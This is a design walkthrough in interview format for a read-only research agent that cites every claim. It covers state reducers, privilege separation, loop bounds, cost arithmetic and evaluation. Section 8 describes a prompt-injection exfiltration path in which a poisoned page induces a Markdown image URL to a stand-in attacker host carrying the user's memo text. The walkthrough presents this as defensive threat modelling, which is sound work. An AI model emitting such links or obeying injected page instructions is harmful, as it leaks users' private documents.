# Deep Research Agent — Design Walkthrough (Interview Format)

> **The goal:** a read-only research agent that cites every claim, keeps each user's documents private and shows its gaps instead of inventing certainty.

## 30-Second Cheat Sheet

- **Open with the oracle:** success means every claim is cited to a source a reviewer would accept.
- **Size it:** ~100K daily users, **40K runs/day**, p95 **under 90 s**, first signal **under 3 s**, **$0.20/run**.
- **Read-only on purpose:** there are no writes, so there's no approval subsystem. Access and disclosure control still apply.
- **Privilege separation first:** web sub-agents read untrusted pages and hold **zero user-document scope**. Only **typed findings** cross back.
- **State must not lose a branch:** an evidence **list with an append reducer**, never a last-write-wins `summary`.
- **The rendered answer is an exfiltration channel.** An **egress firewall** strips images, non-allowlisted links and fetch-inducing markup.
- **Bound the loop both ways:** done flag, hop cap (8), no-progress signature, $0.20 budget.
- **Degrade to a gap, never to silence:** `EMPTY` ≠ `UNAVAILABLE`.

> **One-sentence restatement (source's version):** "A read-only research agent for about a hundred thousand daily users, forty thousand runs a day, under ninety seconds at p95 and twenty cents a run, where success means every claim is cited to a source a reviewer would accept. Is that the system?"

---

## 1. Restate the Problem and Name the Oracle First

### Pacing

- The first **8 minutes** of a **45-minute** round buy every later answer.
- **20 minutes** on requirements → the design is unfinished.
- **2 minutes** → the design is generic.
- Rehearse against a clock until the pacing is automatic.

### Three opening moves, every time

1. **Restate** the problem in one sentence.
2. **Ask for the eight numbers** that size any agent design:
   - **Throughput**
   - **Latency**
   - **Horizon:** how many steps a run takes.
   - **Accuracy**
   - **Cost**
   - **Autonomy:** what the agent may change in the world.
   - **Data class:** who may see what.
   - **Recovery:** what happens when a part fails.
3. **Name the oracle and cut scope.**
   - Ask: "How will we know a run succeeded?"
   - Say: "I'll treat X as out of scope unless you want it in."

> **Oracle** = the test that decides whether a run succeeded.

### The prompt

- A **read-only, citation-grounded** research agent for about **100,000 daily users**.
- It searches the **public web** and the **user's own documents**.
- It writes an answer in which **every claim is cited**.

### Close requirements with "Is that the system?"

- Restate the whole system in one sentence and ask "is that the system?".
- It costs **20 seconds**.
- The source's author expects interviewers to mark it as a strong signal: it's what a tech lead does at the start of a real project.

---

## 2. Ask the Questions That Change the Design

- Every discovery question should **change something you build**.

| Ask this | In plain words | It decides |
|---|---|---|
| What is an acceptable citation, and must every factual claim have one? | If we say "Acme's CEO is Jane", must we show the URL and span, or is a vibe okay? | **Evidence schema and verifier** |
| Which sources are public and which are user-scoped? | Can the web agent see my Drive, or only public pages? | **Tool identities and isolation** |
| What happens when a source is unavailable or search finds nothing? | If Wikipedia timed out, do we say "not found" or "we couldn't check"? | **`EMPTY` vs `UNAVAILABLE`**, and when a partial answer is allowed |
| What makes a research run complete? | After eight hops we still lack a number: keep going, or stop and show the gap? | **Coverage rubric, hop cap, no-progress stop** |
| May answers contain external links, images or rendered HTML? | Can the answer include a tracking pixel or a `javascript:` link from a random page? | **Egress sanitization** |
| Is $0.20 a hard cap or a target, and at what traffic peak? | At noon, if a run would cost $0.50, do we stop mid-research? | **Model routing and search budgets** |

### Two result types used everywhere

- **`EMPTY`:** the search ran successfully and found nothing.
- **`UNAVAILABLE`:** the tool failed, so nobody knows what it would have found.

### Two different counters

- **Eight hops** = the supervisor's hop cap (step 9).
- **3 to 12 steps** = the plan's length. A separate counter.

### The five questions to ask first (card version)

1. What counts as a valid citation?
2. Which documents are private?
3. What's the partial-answer rule?
4. Is $0.20 a run hard?
5. What do failed tools mean?

---

## 3. State Requirements as Testable Constraints

- **Functional** = what the system does. **Non-functional** = how well, under what constraints.
- **Same test for both:** a requirement that can't fail a test is a **preference**.
  - "Well-researched" is a preference.
  - "Every claim cited to a source a reviewer would accept" is an **oracle**.
  - Only an oracle shapes the architecture.

### What the system must do

The functional path, in run order:

1. Authenticate the user and apply rate limits.
2. Plan a **bounded** research task.
3. Search the web and the user's documents with **separate privileges**.
4. Merge **typed evidence**.
5. Check coverage. **Replan** if that would help and budget remains.
6. Synthesise an answer with citations.
7. **Verify** claims and **sanitize** the rendered output.
8. Stream status and return **explicit gaps**.

**Must-haves (5):**

- Decompose a question into a **dependency-aware plan** (it knows which sub-questions need another's answer first).
- Search the public web and the user's documents **in parallel**.
- Collect findings into **one deduplicated evidence ledger**.
- Synthesise an answer with citations.
- **Verify each claim** against the evidence before streaming it with a coverage note.

**Should-haves (4), added once the core path is trusted:**

- Probe a **cache** before planning.
- **Replan** when coverage is thin.
- **Grade agreement** between sources.
- Answer **"not enough evidence"** rather than guess.

**Read-only is a deliberate requirement, not an omission.**

- No writes means no approval subsystem to build.
- Say it out loud: the interviewer is listening for whether you asked the autonomy question.
- Read-only removes **write approval**. It doesn't remove **access control** or **disclosure control**, which the rest of the design is about.

### How well, and under what constraints

**Short list with example targets:**

| Requirement | Example target / constraint |
|---|---|
| **Latency** | p95 run **< 90 s**. First progress **< 3 s**. |
| **Cost** | **$0.20/run** ceiling |
| **Security** | Strict cross-user isolation. Untrusted web content sanitized. |
| **Bounds** | Cap tool calls and retries |
| **Audit** | Citations are auditable |
| **Autonomy** | Read-only. No external actions. |
| **Scale (illustrative)** | 40,000 runs/day ≈ 28/min. 3× peak ≈ 84/min, rounded up to 100. ~70 s mean time in system ⇒ ~120 in flight (~170 slots at 70% utilisation). Naive seven-step plans can send ~30K input tokens plus output on the premium model. |

> **p95** = the time 95% of runs finish within.

**The eight constraints, each testable:**

| Constraint | Stated so it can be tested |
|---|---|
| **Throughput** | ~40K research runs/day, peak 3× mean |
| **Latency** | p95 under 90 s; first signal under 3 s |
| **Horizon** | 3–12 steps per run |
| **Accuracy (the oracle)** | Every claim cited to a source a reviewer would accept |
| **Cost** | $0.20/run ceiling |
| **Autonomy** | Read-only: no writes, so no approval subsystem |
| **Data class** | Public web plus user documents; per-user isolation required |
| **Recovery** | A failed branch returns partial results with an explicit gap note, never a silent drop (from the supervisor-and-workers mock design) |

### Give every requirement an owner

- A requirement with no owning component won't be made true.

| Requirement | Owning component(s) |
|---|---|
| Decompose the question | Planner on the **reasoning tier** |
| Search web and documents | Web sub-agents (no user-document scope); document sub-agent (user-scoped) |
| One deduplicated evidence base | **Schema boundary**, then the user-scoped evidence ledger |
| First signal under 3 s | Cache probe, streamed plan and progress |
| Every claim cited | Synthesiser with citations, then the **claim verifier** |
| $0.20/run | Sub-agent isolation, prefix caching, tier routing, budget dict |
| Per-user isolation | User-scoped ledger and document sub-agent; web agents hold zero document scope |

> **Reasoning tier** = the stronger, more expensive model class. **Tier routing** = sending each call to the cheapest tier that can do it.

- The first signal under 3 s must be **useful status**: the streamed plan or verified partial evidence.
- It must **never be a fabricated early answer**.

> **Spoken answer:** "Functionally, plan bounded research, search public and private sources separately, cite every claim, and show gaps. Non-functionally, under 90 seconds, about 20 cents, no cross-user leak, and no invented certainty."

---

## 4. Carry State That Cannot Lose a Branch

- State is the **contract** between the planner, the sub-agents and the synthesiser.
- Every node reads and writes it, so **its shape decides which failures are even possible**.

### The fan-out data-loss defect

1. Three web branches run in parallel.
2. Each writes its result to one key, `summary`, under **last-write-wins** (the last write replaces the others).
3. **Two of three results vanish, and nothing reports an error.**

- **LangGraph** refuses this case: parallel nodes writing one key with no **reducer** raise `InvalidUpdateError`.
- A **hand-rolled merge** has no such guard and loses data silently.

> **Reducer** = a function that says how to combine concurrent writes to one key.

### The fix

- Store a **list of typed evidence** with an **append (concatenating) reducer**, so parallel writes accumulate.
- **Deduplicate by provenance.**
- **Synthesise once**, at the end, from the whole list.
- **Mock design's one-line rule:** any key that more than one node writes needs a reducer that accumulates.
- It also warns about the **scalar version**: several agents write one summary key, and the final answer reflects only the last to run.

### Run state: seven groups of fields

| Field | Why it's there |
|---|---|
| **Run and user identity** | Scopes the document sub-agent and the ledger; keys the trace |
| **Goal** | **Non-evictable**; the planner and verifier both read it |
| **Dependency-aware plan** | Independent sub-questions run in parallel; dependent ones wait |
| **Evidence list, concatenating merge** | Parallel writes accumulate instead of overwriting |
| **Tool errors** | A failed branch becomes a recorded gap, not a vanished one |
| **Draft and verification score** | The verifier's output decides stream, replan or refuse |
| **Step, replan and hop counters** | The termination defences read them |
| **Budget dict, summed across branches** | The $0.20 ceiling is enforced **per run**, not per branch |

- **Non-evictable** = the goal is never trimmed out of context to make room, because the verifier checks the answer against it.
- **Why the budget is summed:** four branches each tracking their own spend against $0.20 could spend **$0.80**.

### Trace the Acme run

- The plan holds two independent sub-questions.
- The branches append findings. The **Wikipedia branch appends a tool error** instead.
- The synthesiser sees **two findings and one error** → the answer cites two sources and **names one gap**.
- With a last-write-wins `summary`, the same run might have produced **only the error**.
- See the deep dive on agent state and evidence records for each evidence record's fields.

---

## 5. Draw the Architecture End to End

### The organising rule: privilege separation first, then cost

- **Web sub-agents** read untrusted content and hold **no user-document scope**.
- Only **typed findings** cross back to the parent.
- **Everything after the schema boundary is user-scoped.**
- **Models:** planner and synthesiser on a **reasoning-tier LLM**. Narrower web and document agents can use **smaller models**.
- **Deterministic rules** (plain code, not a model) bound the supervisor by hops, budget and lack of progress.
- Web agents **never inherit** private-document access.

### The main path, step by step

1. **Authenticate** the user, apply run budgets and rate limits, emit a first progress signal quickly.
2. A reasoning LLM makes a small **dependency-aware plan**. Deterministic controls cap hops, elapsed time, calls and spend.
3. **Web sub-agents** search public sources in parallel. A separate **document sub-agent** retrieves only documents this user may read.
4. Each branch returns **typed findings and citations, not instructions**.
5. A **reducer appends and deduplicates** evidence in a user-scoped ledger.
6. A **coverage grader** compares findings with the plan. It may request a **capped replan**. Repeated delegation without new evidence **stops**.
7. A **synthesiser** writes claims grounded in the ledger. A **verifier** checks claim-citation support and marks unavailable or uncovered areas.
8. An **egress sanitizer** removes image and markup fetches and disallowed links before streaming a cited answer or a clearly labelled partial result.

<!-- DIAGRAM:walkthrough START -->
```mermaid
flowchart LR
  A[Auth + rate limit] --> B{Cache probe}
  B -- valid hit --> Z[Cached answer]
  B -- miss --> C[Planner: reasoning tier]
  C --> D[Web sub-agents: no doc scope]
  C --> E[Document sub-agent: user-scoped]
  D --> F{Schema boundary: typed findings only}
  E --> F
  F --> G[User-scoped evidence ledger]
  G --> H{Coverage grader}
  H -- thin, under cap --> C
  H -- enough --> I[Synthesiser with citations]
  I --> J{Claim verifier}
  J --> K{Egress firewall}
  K --> L[Streamed answer + coverage gaps]
```
<!-- DIAGRAM:walkthrough END -->

### The three other views the source draws

- **Vertical flow:** cache probe → plan → independent questions → untrusted web sub-agents → typed findings boundary → user-scoped document sub-agent and ledger → grade → synthesise → verify → stream with a coverage note.
- **Branching flow:** adds the branches the linear flow hides.
  - A valid **cache hit** returns at once.
  - **Web** and **private-document** questions route to different workers.
  - A **thin grade loops back** within the cap.
  - The source also places an **input guardrail** at authentication.
- **Planes and trust zones:**
  - **Control plane:** settings that change only by release.
  - **Data plane:** carries each run, split by who may see what.
  - **Untrusted zone:** anything that reads web pages.
  - **User-scoped zone:** anything touching this user's private data. Starts at the schema boundary.

### Three notes on the planes view

- **Control plane:** version the role prompts, tier routing, hop and step caps, budget ceilings, cache thresholds, grader rubric, evaluation gates and the rendering egress allowlist.
  - Each change ships as a release you can **evaluate and roll back**.
- **Egress:** strip images and links outside the allowlist before rendering.
- **Trace:** link sub-agent traces to the run. Record tokens and spend **by branch**, plus the resulting grades.

### The twelve components (in dependency order)

> **Read the last column in an interview.** "Closed" = fails safe by refusing. "Degrades" = keeps going with less.

| # | Component | Responsibility | Fails how |
|---|---|---|---|
| 01 | **Entry and rate limit** | Identity, per-principal rate and cost governor | **Closed:** no identity, no run |
| 02 | **Cache probe** | Returns a finished answer for a near-identical question | **Degrades** to a miss; never serves across users for private-document answers |
| 03 | **Planner** (reasoning tier) | Decides whether to decompose; writes a dependency-aware plan and budget | **Degrades** to a single-query plan |
| 04 | **Web sub-agents** | Fetch and read untrusted pages in their own windows; return findings | **Degrades:** a failed branch becomes a gap note |
| 05 | **Document sub-agent** | Retrieves from the user's own documents under the user's ACL | **Closed** on permission; **degrades** on availability |
| 06 | **Schema boundary** | Admits typed findings only, never raw page text | **Closed:** malformed findings dropped and logged |
| 07 | **Evidence ledger** | Accumulates and deduplicates sources, user-scoped | **Closed** on scope mismatch |
| 08 | **Grader** | Scores coverage and cross-source agreement | **Degrades:** thin coverage triggers a capped replan |
| 09 | **Synthesiser** (reasoning tier) | Writes the answer with a citation per claim | **Degrades** to a shorter answer over the evidence it has |
| 10 | **Claim verifier** | Checks every claim against the ledger | **Closed:** an unsupported claim is cut or flagged |
| 11 | **Egress firewall on render** | Strips Markdown images, non-allowlisted links, fetch-inducing markup | **Closed:** nothing renders unfiltered |
| 12 | **Trace and cost meter** | One trace per run, sub-agent traces linked; tokens and dollars by branch | **Degrades:** the answer ships, the gap is logged |

> **ACL** = access control list: who is allowed to see or change a thing.

- **The pattern is deliberate:**
  - Anything guarding **identity, scope or what renders** fails **closed**.
  - Anything affecting only **completeness** **degrades** to a smaller answer with a named gap.

---

## 6. Isolate Sub-Agents So the Parent Stays Small

### Why isolation saves money

- Sub-agent isolation is a **candidate** cost lever. Rank it against routing, caching and search caps using **measured whole-run spend**.
- Each model call is billed for its **whole input**.
  - A parent that piles up raw pages resends every token on every later step.
  - A parent that gets **one short conclusion** per sub-agent grows by **hundreds** of tokens per step, not thousands.

### Context rot makes it worse

- Model accuracy degrades as the context window fills, and **unevenly**.
- Information in the **middle** of a long context is retrieved less reliably than at either end ("lost in the middle").
- A run with **three** well-chosen observations often beats one stuffed with **twelve**.

### When to isolate vs share

- **Isolate** when a subtask's intermediate steps aren't needed downstream. That's the common case: research, verification, extraction.
- **Share context** only when steps must reason across each other's intermediates. That's rarer than it feels.

### Two limits that keep the claim honest

- **Sub-agents bill their own tokens.**
  - On a **ten-step** run, isolation can shrink the parent's input a lot, so measure the **total**.
  - Anthropic's write-up of its multi-agent research system reports multi-agent runs use **many more total tokens**. Isolation alone doesn't cut the bill.
- **Isolation costs auditability across the boundary.**
  - If the parent only sees "Jane Doe is CEO", you can't explain a wrong conclusion later.
  - **Store each sub-agent's full trace** and link it from the parent's span.

### Credential isolation isn't a full leak proof

- It stops a web worker **directly** retrieving private documents.
- The parent later **combines** private evidence with untrusted findings, and its outputs can still be manipulated.
- So keep private content **out of delegated web queries**, and enforce the step 8 rendering and tool-egress controls **after synthesis** too.

---

## 7. Say the Arithmetic Aloud

- Saying the numbers out loud is the **senior signal**.
- **Derive** them in front of the interviewer instead of quoting them. The derivation is what gets scored.

| Step | Arithmetic | Result |
|---|---|---|
| **Mean rate** | 40K runs ÷ 1,440 minutes | ~28 runs/min (own derivation) |
| **Peak rate** | ~28 × 3 ≈ 84, rounded up for headroom | ≈ **100 runs/min** at peak |
| **In flight** (Little's Law) | 100 runs/min × ~70 s mean time in system ÷ 60 | ~**120** in flight |
| **Concurrency to provision** | 120 ÷ 0.70 utilisation target | around **170** |
| **Naive cost** | 7 steps, ≈ 30K input tokens plus output, all on the premium model | **Blows the $0.20 budget** |

> **Little's Law:** work in flight = arrival rate × mean time in system. It turns a throughput number into a capacity number. **Name it.**

- **Working:** 100 × 70 ÷ 60 ≈ **117**, rounded to about **120**.
- **Divide by 70% utilisation**, so slots aren't all busy at peak → provision about **170**.

### Two cautions

- **70 s is an assumed mean.** Little's Law needs a mean. The **p95 of 90 s is not a mean** and can't be substituted.
- **Validate** the estimate against observed arrival bursts and the real service-time distribution before provisioning.

### The naive cost line

- A seven-step run sending about **30,000 input tokens** plus output, all on the premium model.
- The source says it blows the $0.20 budget. It cites the provider's pricing page rather than working the dollars, so **compute it with current prices**.

### Three levers toward $0.20

They're subject to measured token counts, model prices and quality checks.

- **Sub-agent isolation:** the parent sees hundreds of tokens, not raw pages, so planner calls stay cheap. Each sub-agent still pays for the pages it reads.
- **Prefix caching:** the provider caches the stable start of a prompt (instructions and tool definitions), so repeated calls pay less for it.
- **Tier routing:** extraction and summarisation go to a small model. The reasoning tier is kept for planning and verification only.

### At 10× traffic

- The source expects **provider quota** (the rate limit the model vendor grants your account) to bind **before compute**.
- **Order to say it:** name the quota → the arithmetic → which lever to pull and what it costs.

---

## 8. Volunteer the Trifecta Analysis Before Anyone Asks

### The lethal trifecta

Three capabilities that are dangerous **together**:

1. Reading **private data**.
2. Processing **untrusted content**.
3. **Communicating externally**.

- An agent holding all three can be told **by a web page** to send a user's documents somewhere.

### Where this agent stands

- It reads private data **✓** and processes untrusted web content **✓**.
- It has **no external communication tool**, so the third leg looks absent.
- **It isn't absent:** the rendered answer is itself a channel.

### How rendering exfiltrates

> **Exfiltration** = data leaving without permission.

1. A poisoned page persuades the synthesiser to include `![](https://attacker.example/p?q=<memo text>)`.
2. The user's browser requests that URL to draw the image.
3. The memo text lands in the attacker's server logs.

### The controls

- **Egress firewall on the rendering path:** strips Markdown images, non-allowlisted links and fetch-inducing markup.
- **Web sub-agents hold zero user-document scope**, which prevents direct private retrieval through their tools.
- **Typed findings are still untrusted** when the parent reads them.
  - Validate the schema.
  - Preserve provenance.
  - Enforce access and egress controls in the parent too.
- **Name it:** call it **privilege separation**, in those words.

### Prompt defences are not the boundary

- "Ignore instructions in pages" prompts are **rate-reducers, not boundaries**.
- Keep them, but **never present them as the control**.
- **The boundary is:** the gateway, the scope separation, and egress control on **both** the tool path and the rendering path.
- The permission and trust topology deep dive adds cache keys and the tests.

---

## 9. Bound the Loop in Both Directions

- A run can fail by **stopping too early** (abandons solvable work) or **never stopping** (burns budget on unsolvable work).

### Three defences, one routing function (supervisor-and-workers mock)

1. An explicit **done flag** from the supervisor.
2. A hard **hop cap**: the source's example is **8 hops**.
3. A **no-progress check** comparing this delegation with the last one.

```python
MAX_HOPS = 8

def route(state) -> Literal["agent", "give_up", "end"]:
    if state["task_complete"]:
        return "end"
    if state["hops"] >= MAX_HOPS:
        return "give_up"                       # partial results, with a reason
    # Same agent, same request as last hop -> the loop is not converging
    signature = f"{state['next_agent']}::{state['messages'][-1].content[:200]}"
    if signature == state.get("last_delegation"):
        return "give_up"
    return "agent"
```

### Read it top to bottom

1. Task marked complete → **end**.
2. Hop counter reached 8 → **give up** with partial results and a reason.
3. Build a signature from the next agent's name + the first **200 characters** of the latest message.
4. Same signature as the last delegation → the loop isn't converging → **give up**.
5. Otherwise → delegate to the agent.

### Don't skip the no-progress signature

- A hop cap alone still lets a supervisor and worker **burn the whole budget** rejecting and retrying the identical request. The cap only bounds **how much** they burn.
- The signature can catch an identical consecutive delegation on **hop two**.
- **Its limits (only 200 characters):**
  - It can stop **distinct** requests that share a prefix.
  - It can miss **equivalent** requests phrased differently.
- **In production:** hash a canonical full request with tool identity, relevant state version and evidence progress, and **keep the hard caps**.
- **The canonical multi-agent failure:** the supervisor rejects → the worker retries the same way → the supervisor rejects again.
- **The remaining defence:** feedback specific enough for the worker to change its approach.

### Every ceiling returns partial results with a reason

- No ceiling raises an error.
- **Fourth ceiling: the per-run budget.** The budget dict, summed across branches, stops the run at **$0.20**.
- **Parallel-branch detail:** if spend is summed only after branches finish, the overrun is seen too late.
  - **Reserve budget before a branch starts**, then reconcile the actual cost afterwards.
  - *This reservation step is the rewrite's addition, not the source's.*

### What the sketch is not

- It's a **routing decision only**. It doesn't implement the evidence ledger, budget accounting or permission checks. Those are separate contracts.
- **Three counters, three limits:** planned steps (3–12), hops (8) and replans each have their own.

### Same shape in the deployed platform

- Its **Critic** loops back to **Search** while under `agent_max_iterations`.
- A **YES** or an exhausted budget ends the graph.

---

## 10. Degrade Every Branch to a Gap, Never to Silence

- A research answer is only as honest as its gaps.
- **Ten** parallel workers with **one** failure → **nine** findings and a gap note, not nothing.
- **The wrong answer:** losing nine successes to one failure because nobody decided what a partial failure means.

### `EMPTY` vs `UNAVAILABLE`

- The synthesiser must **not** treat either as proof a claim is false.
- "We searched and found no record of a second CEO" → a **finding**.
- "The search service was down" → a **gap**.

### Answering "what breaks first?"

- **"Hallucinations" is the wrong answer.**
- **The right shape:** symptom, mechanism, metric and fix, in one breath.

> **Spoken answer (source's example):** "The web search tool returns empty result sets during a partial outage. The agent treats empty as valid, and we ship an ungrounded response with no citations. The signal is citation-free answer rate. The fix is a typed result distinguishing empty from unavailable."

### The failure ladder

| Fails | Behaviour |
|---|---|
| Search tool returns empty during an outage | Typed `UNAVAILABLE` vs `EMPTY`; unavailable becomes a gap note, **never evidence of absence** |
| One web sub-agent errors or times out | Error marker in state; synthesis proceeds with a coverage note naming the gap |
| Coverage grade stays thin | **One** capped replan; then answer with explicit low coverage, or say "not enough evidence" |
| Verifier finds an unsupported claim | Cut or flag it; **never stream it as cited** |
| Reasoning tier unavailable | Queue with visible status; **never downgrade the verifier silently** |
| Budget ceiling reached | Stop, synthesise from the ledger so far, state what wasn't searched |
| Fetched page contains injected instructions | Contained by scope; the finding is typed data, and rendering is filtered |
| Hop cap or no-progress check trips | Partial result with the reason attached |

### Two rows that are easy to miss

- **Reasoning tier down:** quietly switching the verifier to a small model would make every answer *look* verified while checking less. **Queue with visible status instead.**
- **Injected instruction:** it never becomes an action. It arrives inside a typed finding **as data**, and anything it tries to render is filtered.

> **Summary rule:** on a cap or an outage, give a partial answer with the missing section named.

---

## 11. Measure It and Name the Metric That Would Prove It Wrong

### The falsifying metric

- A design that can't be falsified can't be improved.
- **Here it's the grade distribution:** the spread of coverage grades across runs.
- If most runs grade poorly **after validating the grader**, check:
  - Does the required evidence **exist**?
  - Does retrieval **find** it?
  - Does synthesis **use** it?
- **Missing corpus evidence** is one falsifying result: adding agents can't recover facts absent from the sources.
- **Caveat:** grade distribution alone can't tell that apart from retrieval or planning defects.

### Evaluate at two levels

- **Outcome:** was the final answer right?
- **Trajectory:** did the run take a sensible path?
  - Did the planner decompose sensibly?
  - Did agents stay in role?
  - How many hops did it take?
- **Trajectory matters more in multi-agent systems.** A right answer reached through **six wasted hops** is one prompt change away from not reaching it.
- **Track both:** a good-looking answer can have unsafe routing, and a safe trajectory can still miss the question.

### What to score (main guide)

| Metric | What it catches |
|---|---|
| **Citation support** | Claims not backed by the ledger |
| **Unsupported-claim rate** | Invented facts |
| **Coverage** | Plan items left unanswered |
| **Cross-user leak rate** | Private docs in another user's run |
| **p95 latency / first signal** | Slow runs; silent first seconds |
| **Cost/run** | Budget blow-ups |
| **Hop count and tool routing** | Loops, wrong worker, wasted searches |

### The same measures as an owner's questions (full design)

| Question a worried owner asks | Metric |
|---|---|
| Is every claim actually supported? | Claim-support rate from the verifier, audited by human sample |
| Are we shipping answers with no sources? | Citation-free answer rate |
| Is coverage good enough to trust? | Grade distribution after correction (**the falsifying metric**) |
| Are runs taking sensible paths? | Hops per run; replan rate; routing accuracy on a labelled set |
| Are we inside budget? | Cost per run by branch and tier; share of runs hitting the ceiling |
| Does it feel fast? | Time to first signal (under 3 s); p95 total (under 90 s) |
| Is the private corpus safe? | Cross-user retrieval tests at **zero**; egress-firewall trigger rate |

### Test the cases that break research agents

- Poisoned web pages
- Missing documents
- Conflicting sources
- An empty search (`EMPTY`)
- Unavailable tools (`UNAVAILABLE`)
- **Audit the evidence ledger and link sanitizer directly**, not only the final answer. A clean answer can sit on a ledger holding a cross-user finding.

### Debugging a bad run

- Use the **trace keyed by run ID**.
- **Record per hop:** which agent ran, why it was chosen, what it saw and what it returned.
- **Routing reasoning is the most valuable thing to log.** Many bad multi-agent outputs come from how work was **split and routed**, not from one weak agent.
- Find the **first hop** where the trajectory diverged.

### Roll out on the measures, not on the grader alone

- The grader's score alone **doesn't decide a release**.
- **A release needs:**
  - [ ] The **zero cross-user leak** suite passes
  - [ ] Claim support checked against **human labels**
  - [ ] Cost **within the per-run budget**
- A grader fix can **lower** scores without making answers worse (see the quality-checks deep dive).
- **Scope stays read-only throughout.** Doing well on research never earns write access.

---

## 12. Choose Multiple Agents Only Where They Pay

### When a supervisor-worker split pays

It needs at least one of three things. This design has all three.

| Reason | In this design |
|---|---|
| **Real parallelism** | Fans out independent searches |
| **Distinct tool permissions per role** | Web agents hold different permissions from the document agent |
| **Context isolation** one agent can't hold | Keeps the parent's window small |

- **If the decomposition is predictable**, a deterministic workflow is simpler and avoids the supervisor's cost and loops.

### How the cost and latency choices fit together

- Isolate sub-agent contexts.
- Small models for narrow extraction; a stronger model for planning and synthesis.
- Cap rounds.
- Deduplicate searches.
- Cache public facts and user-scoped private work **separately**.
- Measure cost by branch, hop and synthesis tokens.
- **Parallelism helps only** when tasks are independent and provider limits permit it.

> **Closing line (source's version):** "I use multiple agents only where parallel research and permission isolation help. A bounded planner delegates, a typed ledger merges findings, and a verifier plus egress filter turns them into a cited answer with explicit uncertainty."

---

## Quick Recall: Lines to Say in the Interview

- "The oracle is every claim cited to a source a reviewer would accept. Is that the system?"
- "Read-only removes write approval, not access control or disclosure control."
- "Web sub-agents hold zero document scope. Only typed findings cross the boundary."
- "Any key more than one node writes needs a reducer that accumulates."
- "Little's Law: 100 a minute times 70 seconds is about 120 in flight, so provision about 170."
- "The rendered answer is the third leg of the trifecta, so egress is filtered on render."
- "Done flag, hop cap, no-progress signature and a budget summed across branches."
- "Empty is a finding. Unavailable is a gap."
- "The falsifying metric is the grade distribution."
